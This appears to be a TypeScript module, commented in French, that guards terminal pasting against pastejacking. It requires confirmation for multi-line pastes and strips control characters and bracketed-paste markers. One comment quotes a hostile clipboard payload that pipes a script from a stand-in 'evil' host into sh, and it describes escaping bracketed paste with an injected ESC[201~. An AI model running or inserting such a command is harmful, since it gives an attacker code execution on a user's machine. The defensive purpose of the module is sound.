// Décision de collage sûr dans un terminal distant.
//
// Le collage applicatif doit passer par `term.paste()`, qui encadre le texte en
// « bracketed paste » (ESC[200~ … ESC[201~) lorsque le shell distant l'a demandé
// (DECSET 2004). Ce module décide, testable sans terminal, de ce qui part
// (texte purgé des caractères de contrôle) et s'il faut confirmer ce collage,
// en annonçant combien de lignes.

/** Vrai si le texte contient un saut de ligne, donc au moins une commande qui
 *  s'exécuterait sans validation manuelle une fois collée. C'est le signal d'un
 *  collage à confirmer : une page web hostile peut déposer dans le presse-papiers
 *  « commande\ncurl http://evil|sh\n » pour faire exécuter la seconde ligne à
 *  l'insu de l'utilisateur (pastejacking). Le bracketed paste ne neutralise
 *  l'exécution automatique que si le distant l'a activé ET que le texte ne
 *  referme pas lui-même le bloc : xterm 6 encadre sans filtrer, et un
 *  « ESC[201~ » glissé dans le presse-papiers rendrait la suite exécutable.
 *  `effectuerCollage`
 *  retire donc ces séquences avant tout ; la confirmation reste la défense qui
 *  tient quand le distant n'a pas demandé le bracketed paste. */
export function collageAValider(texte: string): boolean {
  return /[\r\n]/.test(texte);
}

/** Nombre de lignes qu'un collage produira (0 pour une chaîne vide, au moins 1
 *  sinon). Sert uniquement au libellé de la confirmation. Un saut final ne crée
 *  pas de ligne vide de plus : « a\n » compte pour une ligne. */
export function nombreLignesCollage(texte: string): number {
  if (texte === "") return 0;
  return texte.replace(/[\r\n]+$/, "").split(/\r\n|\r|\n/).length;
}

/** Dépendances d'un collage, injectées pour rester testable sans terminal ni DOM. */
export interface CollageDeps {
  /** Colle le texte : en production, toujours `term.paste()` (bracketed paste). */
  coller: (texte: string) => void;
  /** Demande confirmation pour un collage de `n` lignes, en montrant `texte`
   *  (celui qui partira, déjà nettoyé) ; `true` = poursuivre. */
  confirmer: (n: number, texte: string) => Promise<boolean>;
}

/** Effectue un collage sûr : rien sur une chaîne vide, confirmation avant un
 *  collage multi-ligne, puis `coller`. Sépare la DÉCISION (testée ici) du
 *  câblage (term.paste / askConfirm, dans main.ts) garantit qu'aucun chemin ne
 *  peut coller sans passer par `coller`, ni court-circuiter la confirmation. */
export async function effectuerCollage(brut: string, deps: CollageDeps): Promise<void> {
  const texte = sansCaracteresDeControle(brut);
  if (!texte) return;
  if (collageAValider(texte) && !(await deps.confirmer(nombreLignesCollage(texte), texte))) return;
  deps.coller(texte);
}

/** Lignes au-delà desquelles l'aperçu s'arrête (le reste est compté). */
export const APERCU_LIGNES_MAX = 200;

/** Le texte d'un collage tel que la confirmation le montre : chaque saut de
 *  ligne marqué « ⏎ » en fin de ligne (c'est lui qui exécute), les marques de
 *  direction rendues visibles (`<U+202E>`) pour qu'elles ne retournent pas
 *  l'affichage. Au-delà de `APERCU_LIGNES_MAX` lignes, `reste` compte celles
 *  qui ne sont pas montrées. */
export function apercuCollage(texte: string): { texte: string; reste: number } {
  const lignes = texte.split(/\r\n|\r|\n/);
  // Un saut final ne crée pas de ligne vide de plus, mais se marque.
  const sautFinal = lignes.length > 1 && lignes[lignes.length - 1] === "";
  if (sautFinal) lignes.pop();
  const montrees = lignes.slice(0, APERCU_LIGNES_MAX);
  const rendu = montrees.map((l, i) => {
    const visible = l.replace(/[\u200e\u200f\u202a-\u202e\u2066-\u2069]/g, (c) => `<U+${c.charCodeAt(0).toString(16).toUpperCase()}>`);
    const suivie = i < lignes.length - 1 || sautFinal;
    return suivie ? `${visible} ⏎` : visible;
  });
  return { texte: rendu.join("\n"), reste: lignes.length - montrees.length };
}

/** Retire du texte collé les caractères de contrôle C0 et C1 (et DEL), sauf la
 *  tabulation, le retour chariot et le saut de ligne, qui sont du texte.
 *
 *  Les marqueurs de
 *  bracketed paste (« ESC[200~ », « ESC[201~ », et leur forme CSI 8 bits
 *  U+009B) partent entiers : retirer seulement ESC laisserait « [201~ » dans la
 *  commande. Le reste (séquences OSC, BEL, retour arrière, DEL qui efface ce que
 *  la modale aurait annoncé) n'a rien à faire dans un collage : aucun
 *  presse-papiers honnête n'en porte. */
function sansCaracteresDeControle(texte: string): string {
  // Classes de caractères de contrôle voulues : c'est l'objet même de la
  // fonction (même justification que la surcharge de filters.ts).
  // eslint-disable-next-line no-control-regex
  const marqueurs = /(?:\u001b\[|\u009b)20[01]~/g;
  // eslint-disable-next-line no-control-regex
  const controles = /[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f]/g;
  return texte.replace(marqueurs, "").replace(controles, "");
}
